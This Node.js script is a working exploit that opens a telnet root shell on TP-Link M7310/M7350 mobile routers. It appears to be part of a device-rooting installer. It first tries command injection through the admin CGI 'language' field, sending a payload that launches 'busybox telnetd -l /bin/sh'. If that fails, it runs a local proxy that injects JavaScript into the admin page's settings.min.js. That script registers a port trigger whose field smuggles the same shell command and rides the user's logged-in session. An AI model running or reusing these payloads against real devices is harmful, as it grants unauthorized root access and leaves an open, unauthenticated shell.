#!/usr/bin/env node
// Open a telnet root shell on :23.
//   v3 / M7310: command-injection via the admin CGI "language" field
//   v5 / v9:    proxy that injects JS into settings.min.js to register a
//               telnetd port-trigger in the authenticated session
// Usage: node root-device.js <ip>   (default 192.168.0.1)
const http = require('http');
const net = require('net');

const IP = process.argv[2] || '192.168.0.1';
const PROXY_PORT = 4000;

function telnetWorks(timeout = 4000) {
  return new Promise((resolve) => {
    const s = net.connect(23, IP);
    let got = '';
    const done = (ok) => { try { s.destroy(); } catch {} resolve(ok); };
    s.setTimeout(timeout);
    s.on('connect', () => { s.write('echo RHCHK$((1+1))\n'); });
    s.on('data', (d) => { got += d.toString('latin1'); if (got.includes('RHCHK2')) done(true); });
    s.on('timeout', () => done(/RHCHK2/.test(got)));
    s.on('error', () => done(false));
    s.on('close', () => done(/RHCHK2/.test(got)));
  });
}

function post(path, body) {
  return new Promise((resolve) => {
    const req = http.request({ host: IP, port: 80, path, method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } },
      (res) => { let b = ''; res.on('data', c => b += c); res.on('end', () => resolve({ status: res.statusCode, body: b })); });
    req.on('error', () => resolve({ status: 0, body: '' }));
    req.write(body); req.end();
  });
}

async function tryDirectInjection() {
  // v3 M7350: /cgi-bin/qcmap_web_cgi ; M7310 v1: /cgi-bin/web_cgi
  const payload = '{"module": "webServer", "action": 1, "language": "EN\';echo $(busybox telnetd -l /bin/sh);echo 1\'"}';
  const reset = '{"module": "webServer", "action": 1, "language": "en"}';
  for (const ep of ['/cgi-bin/qcmap_web_cgi', '/cgi-bin/web_cgi']) {
    const r = await post(ep, payload);
    if (r.status === 404 || r.status === 0) continue;
    await post(ep, reset);
    await new Promise(r => setTimeout(r, 1200));
    if (await telnetWorks()) { console.log(`[root] telnet opened via direct injection (${ep})`); return true; }
  }
  return false;
}

// JS injected into the admin UI to register a telnet-launching port trigger.
const INJECT = `;document.addEventListener("DOMContentLoaded",function(){
  console.log("wg-portal: injecting telnet port-trigger");
  var tries=0, iv=setInterval(function(){
    try{
      if(!window.Globals||!Globals.models||!Globals.models.PTModel){ if(++tries>60){clearInterval(iv);} return; }
      Globals.models.PTModel.add({applicationName:"wg-root",enableState:1,entryId:1,openPort:"2402",openProtocol:"TCP",triggerPort:"$(busybox telnetd -l /bin/sh &)",triggerProtocol:"TCP"});
      clearInterval(iv);
      document.body.innerHTML="<h1 style=font-family:sans-serif>Rooted — return to the installer terminal. You can close this tab.</h1>";
    }catch(e){}
  },1000);
});`;

function startProxy() {
  const server = http.createServer((creq, cres) => {
    const opts = { host: IP, port: 80, path: creq.url, method: creq.method, headers: { ...creq.headers, host: IP } };
    const isSettings = /settings\.min\.js(\?|$)/.test(creq.url);
    if (isSettings) { delete opts.headers['if-modified-since']; delete opts.headers['if-none-match']; }
    const preq = http.request(opts, (pres) => {
      if (isSettings) {
        const chunks = [];
        pres.on('data', c => chunks.push(c));
        pres.on('end', () => {
          const body = Buffer.concat([Buffer.concat(chunks), Buffer.from(INJECT)]);
          const h = { ...pres.headers }; delete h['content-length']; delete h['content-encoding'];
          cres.writeHead(pres.statusCode, h); cres.end(body);
        });
      } else {
        cres.writeHead(pres.statusCode, pres.headers); pres.pipe(cres);
      }
    });
    preq.on('error', () => { cres.writeHead(502); cres.end('proxy error'); });
    creq.pipe(preq);
  });
  return new Promise((resolve) => server.listen(PROXY_PORT, '127.0.0.1', () => resolve(server)));
}

(async () => {
  if (await telnetWorks()) { console.log('[root] telnet already open — device already rooted'); process.exit(0); }
  console.log('[root] trying direct injection (v3/M7310)...');
  if (await tryDirectInjection()) process.exit(0);

  console.log('[root] direct injection did not open telnet; starting browser-proxy (v5/v9).');
  await startProxy();
  console.log('');
  console.log('  ===> Open  http://127.0.0.1:' + PROXY_PORT + '  in your browser');
  console.log('       and LOG IN to the TP-Link admin page. That is the only manual step.');
  console.log('       (This rides your authenticated session to register the root trigger.)');
  console.log('');
  process.stdout.write('[root] waiting for telnet to come up');
  for (;;) {
    await new Promise(r => setTimeout(r, 2000));
    process.stdout.write('.');
    if (await telnetWorks()) { console.log('\n[root] telnet is up — rooted.'); process.exit(0); }
  }
})();
